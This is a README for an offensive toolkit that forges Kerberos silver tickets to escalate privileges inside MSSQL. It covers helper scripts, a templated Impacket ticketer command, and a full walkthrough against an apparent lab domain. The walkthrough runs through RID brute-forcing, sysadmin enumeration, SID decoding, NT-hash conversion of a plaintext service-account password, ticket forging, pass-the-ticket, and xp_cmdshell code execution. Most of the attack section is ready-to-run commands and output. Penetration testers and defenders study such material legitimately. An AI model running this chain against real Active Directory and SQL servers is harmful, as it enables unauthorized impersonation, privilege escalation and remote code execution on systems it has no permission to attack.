## MSSQL Silver Tickets Kit

Short scripts that make easier the escalation of privileges inside MSSQL via forging silver tickets. Having MSSQL service account controlled an attacker can forge kerberos tickets including arbitrary identities within the target server and Active Directory domain. The goal is to include an object that is a sysadmin in the forged ticket to connect to the MSSQL service with its rights by passing the forged ticket to enable and use `xp_cmdshell` for RCE when function is available.

Although its common to default to `Administrator` / `Administrators` / `Domain Admins` / `Enterprise Admins` for the injected objects, enumerating whether an object is a sysadmin its a way of ensuring this privileged rights. The default is to query `enum_logins` to show logins and identify any object with `sysadmin` flag set to `1`, but its common to not have the permission to enum all the logins (`VIEW ANY DEFINITION`), missing entries and only seeing defaults (`sa`, `BUILTIN\Users`). Manually querying for `IS_SRVROLEMEMBER` on each discovered object is a good alternative Ive found useful, and **[`BuildSysadminQuery.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/BuildSysadminQuery.py) creates this long query from a user list and short domain name ready to paste and run**.

In order to forge MSSQL silver tickets need to include the domain SID, which can be discovered via MSSQL with `SUSER_SID` query on known user but output is a raw hex string. **[`DecodeSid.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/DecodeSid.py) decodes this string to the human readable format (`S-1-5-21-...`)**.

To forge the ticket use Impacket's `ticketer.py`. **[`TicketGen.sh`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/TicketGen.sh) is the `ticketer.py` command but filled with the essential flags and organized for easier usage**. 

### Scripts

1. [`BuildSysadminQuery.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/BuildSysadminQuery.py) - Create SQL query from user list to check sysadmins
2. [`DecodeSid.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/DecodeSid.py) - Decode raw hex SID obtained via `SUSER_SID`
3. [`TicketGen.sh`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/TicketGen.sh) - Generate silver ticket with Impacket's `ticketer.py`

### Usage
#### BuildSysadminQuery.py

```
python3 BuildSysadminQuery.py <users.txt> -d <SHORTDN> --compact
```

```
usage: BuildSysadminQuery.py [-h] [-d DOMAIN] [--alias {first,full}] [--compact] infile

Build a bulked IS_SRVROLEMEMBER('sysadmin', ...) query from a usernames list.

Turns a plain one-per-line list of users/groups into a single SELECT that checks
the sysadmin flag for every principal at once (one row, one column per name).

Usage:
    python3 BuildSysadminQuery.py users.txt -d SHORTDN --compact
    python3 BuildSysadminQuery.py users.txt --domain SHORTDN
    cat users.txt | python3 BuildSysadminQuery.py - -d SHORTDN --alias full

Interpreting results:  1 = sysadmin, 0 = valid login but not sysadmin,
                       NULL = that name is not a login on the instance.

positional arguments:
  infile                usernames file (one per line), or - for stdin

options:
  -h, --help            show this help message and exit
  -d DOMAIN, --domain DOMAIN
                        domain/host to prefix, e.g. SHORTDN
  --alias {first,full}  column label: 'first' name (default) or 'full' name
  --compact             emit on one line instead of one check per line
```

#### DecodeSid.py

(Needs `impacket`, if missing install with `pip install impacket`)

```
python3 DecodeSid.py -hex <hex_sid>
```

```
usage: DecodeSid.py [-h] -hex RAW_SID

Convert a raw hex SID string to canonical SID form.

options:
  -h, --help            show this help message and exit
  -hex RAW_SID, --hex RAW_SID
                        Raw SID as a hex string (e.g. 0105000000000005...)
```

#### TicketGen.sh

Edit script

```
ticketer.py \
        -spn SomeThing/<server_FQDN> \
        -domain-sid <SID> \
        -domain <domain.com> \
        -nthash <mssql_service_acc_NT> \
        -groups <groupRID/s> \
        -user-id <userRID> \
        <username>
```

Run it. (`ticketer.py` must be available in current working directory via venv or systemwide installation. For Kali change `ticketer.py` to `impacket-ticketer`).

```
./TicketGen.py
```

Ticket will be saved in current directory (`<username>.ccache`)

### Workflow

1. Connect to MSSQL service (guest session)
2. Enumerate objects with RID cycling, select objects to target
3. Enumerate logins. Build query for targeted objects using [`BuildSysadminQuery.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/BuildSysadminQuery.py) and run the query, identify sysadmin/s and match target username to RID (or, if no sysadmin found, default to administrator / DAs group, ...)
4. Get raw domain user SID and decode with [`DecodeSid.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/DecodeSid.py), strip RID
5. Convert MSSQL service account password to NT hash if hold plaintext
6. Generate ticket with [`TicketGen.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/TicketGen.sh) including idetified sysadmin object/s, SPN, SID, NT hash, etc.

##### Example:

MSSQL service account compromised

```
sql_svc
```
```
YouWillNotKerboroast1ngMeeeeee
```

Connect to MSSQL and enumerate logins

```
mssqlclient.py 'sql_svc:YouWillNotKerboroast1ngMeeeeee@north.sevenkingdoms.local' -target-ip CASTELBLACK -windows-auth
```
```
enum_logins
```

![](screenshots/01.png)

Connected as `guest` and can only enumerate default logins

Enumerate objects via RID cycling

```
nxc mssql CASTELBLACK -u sql_svc -p YouWillNotKerboroast1ngMeeeeee --rid-brute
```

![](screenshots/02.png)

Focus on non-built-in / non-default objects, users and groups

Save RID - Object name list

```
nxc mssql CASTELBLACK -u sql_svc -p YouWillNotKerboroast1ngMeeeeee --rid-brute | tee x.txt
cat x.txt | awk '{print $5,$6,$7}' > objects_rid.txt
```

Save object names list

```
cat x.txt | cut -d'\' -f2 > users.txt
```

Clean list to include only objects to target (admins, custom users and groups)

Use [`BuildSysadminQuery.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/BuildSysadminQuery.py) to build the query from the user list

```
python3 BuildSysadminQuery.py -d NORTH users.txt --compact
```

```
SELECT IS_SRVROLEMEMBER('sysadmin','NORTH\Administrator') [Administrator], IS_SRVROLEMEMBER('sysadmin','NORTH\Domain Admins') [Domain_Admins], IS_SRVROLEMEMBER('sysadmin','NORTH\Stark') [Stark], IS_SRVROLEMEMBER('sysadmin','NORTH\Night Watch') [Night_Watch], IS_SRVROLEMEMBER('sysadmin','NORTH\Mormont') [Mormont], IS_SRVROLEMEMBER('sysadmin','NORTH\AcrossTheSea') [AcrossTheSea], IS_SRVROLEMEMBER('sysadmin','NORTH\arya.stark') [arya], IS_SRVROLEMEMBER('sysadmin','NORTH\eddard.stark') [eddard], IS_SRVROLEMEMBER('sysadmin','NORTH\catelyn.stark') [catelyn], IS_SRVROLEMEMBER('sysadmin','NORTH\robb.stark') [robb], IS_SRVROLEMEMBER('sysadmin','NORTH\sansa.stark') [sansa], IS_SRVROLEMEMBER('sysadmin','NORTH\brandon.stark') [brandon], IS_SRVROLEMEMBER('sysadmin','NORTH\rickon.stark') [rickon], IS_SRVROLEMEMBER('sysadmin','NORTH\hodor') [hodor], IS_SRVROLEMEMBER('sysadmin','NORTH\jon.snow') [jon], IS_SRVROLEMEMBER('sysadmin','NORTH\samwell.tarly') [samwell], IS_SRVROLEMEMBER('sysadmin','NORTH\jeor.mormont') [jeor], IS_SRVROLEMEMBER('sysadmin','NORTH\sql_svc') [sql_svc];
```

Run the query in MSSQL shell

![](screenshots/03.png)

Identified sysadmin `jon` -> `jon.snow` -> RID: `1118`

> Note: Query returning NULL does not mean the object enumerated is not a sysadmin. Any local admin on the SQL host is a candidate for sysadmin, and DAs are effectively implicit sysadmins on some SQL servers without a single explicit sysadmin login.

Get raw domain SID in hex, query any known account

```
select SUSER_SID('NORTH\administrator');
```

![](screenshots/04.png)

`010500000000000515000000a7d9c776ac81da61b0aad2a6f4010000`

Pass the string to [`DecodeSid.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/DecodeSid.py)

```
python3 DecodeSid.py -hex 010500000000000515000000a7d9c776ac81da61b0aad2a6f4010000
```

![](screenshots/05.png)

- `S-1-5-21-1992808871-1641709996-2798824112-500`
- Domain SID: `S-1-5-21-1992808871-1641709996-2798824112`

Convert MSSQL service account plaintext password to NT hash

```
echo -n 'YouWillNotKerboroast1ngMeeeeee' | iconv -t utf-16le | openssl md4 -provider legacy
```

`sql_svc` NT Hash: `84a5092f53390ea48d660be52b93b804`

Create silver ticket with impacket ticketer using [`TicketGen.py`](https://github.com/cac3r/mssql_silver_ticket_kit/blob/main/TicketGen.sh)
- ☑ Invented SPN
- ☑ Domain SID
- ☑ Domain name
- ☑ Service account NT Hash
- ☑ Groups RIDs *(not needed in this example)*
- ☑ User RID

```
nano TicketGen.sh
```

![](screenshots/06.png)

Run

```
./TicketGen.sh
```

`[*] Saving ticket in jon.snow.ccache`

Export and Pass-the-Ticket to connect to MSSQL service as `jon.snow`

```
export KRB5CCNAME=jon.snow.ccache
mssqlclient.py -k castelblack.north.sevenkingdoms.local -windows-auth
```

![](screenshots/07.png)

Connected as `dbo` (database owner) as a sysadmin. Enable and use `xp_cmdshell` for RCE as MSSQL service account.
